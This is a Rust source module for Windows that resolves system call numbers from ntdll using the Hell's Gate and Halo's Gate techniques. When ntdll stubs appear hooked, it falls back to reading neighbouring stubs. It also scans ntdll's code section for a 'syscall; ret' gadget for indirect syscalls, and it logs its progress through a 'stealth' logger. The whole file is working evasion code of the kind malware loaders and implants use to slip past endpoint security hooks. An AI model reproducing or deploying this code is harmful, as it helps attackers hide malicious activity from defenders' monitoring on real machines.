#![allow(dead_code)]

use std::ffi::CString;
use windows::core::PCSTR;
use windows::Win32::System::LibraryLoader::{GetModuleHandleA, GetProcAddress};

use crate::logger::{log_info, log_stealth, log_warn};

const STUB_PREFIX: [u8; 4] = [0x4C, 0x8B, 0xD1, 0xB8];
const JMP_HOOK: u8 = 0xE9;

pub fn resolve_ssn(func_name: &str) -> Option<u32> {
    unsafe {
        let ntdll_cstr = CString::new("ntdll.dll").ok()?;
        let h_ntdll = GetModuleHandleA(PCSTR(ntdll_cstr.as_ptr() as *const u8)).ok()?;

        let name_cstr = CString::new(func_name).ok()?;
        let func_addr = GetProcAddress(h_ntdll, PCSTR(name_cstr.as_ptr() as *const u8))?;
        let addr = func_addr as *const u8;

        let first4 = std::slice::from_raw_parts(addr, 4);
        if first4 == STUB_PREFIX {
            let ssn_bytes = std::slice::from_raw_parts(addr.add(4), 4);
            let ssn =
                u32::from_le_bytes([ssn_bytes[0], ssn_bytes[1], ssn_bytes[2], ssn_bytes[3]]);
            log_stealth(&format!("SSN({}) = {:#X} (Hell's Gate)", func_name, ssn));
            return Some(ssn);
        }

        if *addr == JMP_HOOK {
            log_warn(&format!(
                "{} appears hooked; trying Halo's Gate",
                func_name
            ));
            if let Some(ssn) = halo_gate(addr) {
                log_stealth(&format!("SSN({}) = {:#X} (Halo's Gate)", func_name, ssn));
                return Some(ssn);
            }
        }

        log_info(&format!("SSN({}) could not be resolved", func_name));
        None
    }
}

pub fn find_syscall_gadget() -> Option<usize> {
    unsafe {
        let ntdll_cstr = CString::new("ntdll.dll").ok()?;
        let h_ntdll = GetModuleHandleA(PCSTR(ntdll_cstr.as_ptr() as *const u8)).ok()?;
        let base = h_ntdll.0 as *const u8;

        let dos = base as *const winapi::um::winnt::IMAGE_DOS_HEADER;
        if (*dos).e_magic != 0x5A4D {
            return None;
        }
        let nt_off = (*dos).e_lfanew as usize;
        let nt = base.add(nt_off) as *const winapi::um::winnt::IMAGE_NT_HEADERS64;
        if (*nt).Signature != 0x0000_4550 {
            return None;
        }

        let file_hdr = &(*nt).FileHeader;
        let sec_off = nt_off
            + 4
            + std::mem::size_of::<winapi::um::winnt::IMAGE_FILE_HEADER>()
            + file_hdr.SizeOfOptionalHeader as usize;

        let num_sections = file_hdr.NumberOfSections as usize;
        for i in 0..num_sections {
            let sec = base.add(
                sec_off + i * std::mem::size_of::<winapi::um::winnt::IMAGE_SECTION_HEADER>(),
            ) as *const winapi::um::winnt::IMAGE_SECTION_HEADER;
            let name = &(*sec).Name;
            let is_exec = ((*sec).Characteristics & 0x20000000) != 0;
            if name[0] == b'.' && name[1] == b't' && name[2] == b'e' && name[3] == b'x' && name[4] == b't' && is_exec {
                let va = (*sec).VirtualAddress as usize;
                let vsize = *(*sec).Misc.VirtualSize() as usize;
                let scan = base.add(va);
                let scan_len = vsize.min(0x20000);

                let mut i = 0usize;
                while i + 2 < scan_len {
                    let b0 = *scan.add(i);
                    let b1 = *scan.add(i + 1);
                    let b2 = *scan.add(i + 2);
                    if b0 == 0x0F && b1 == 0x05 && b2 == 0xC3 {
                        let gadget = scan.add(i) as usize;
                        log_stealth(&format!(
                            "Indirect syscall gadget found at {:#X}",
                            gadget
                        ));
                        return Some(gadget);
                    }
                    i += 1;
                }
                log_warn("No `syscall; ret` gadget found in ntdll .text");
                return None;
            }
        }
        None
    }
}

unsafe fn halo_gate(hooked_addr: *const u8) -> Option<u32> {
    let func_start = hooked_addr as usize;

    for delta in 1..=64usize {
        let down = func_start.wrapping_sub(delta * 32);
        if let Some(ssn) = try_read_stub(down as *const u8) {
            return Some(ssn.wrapping_add(delta as u32));
        }

        let up = func_start.wrapping_add(delta * 32);
        if let Some(ssn) = try_read_stub(up as *const u8) {
            return Some(ssn.saturating_sub(delta as u32));
        }
    }

    None
}

unsafe fn try_read_stub(addr: *const u8) -> Option<u32> {
    let first4 = std::slice::from_raw_parts(addr, 4);
    if first4 == STUB_PREFIX {
        let ssn_bytes = std::slice::from_raw_parts(addr.add(4), 4);
        Some(u32::from_le_bytes([
            ssn_bytes[0],
            ssn_bytes[1],
            ssn_bytes[2],
            ssn_bytes[3],
        ]))
    } else {
        None
    }
}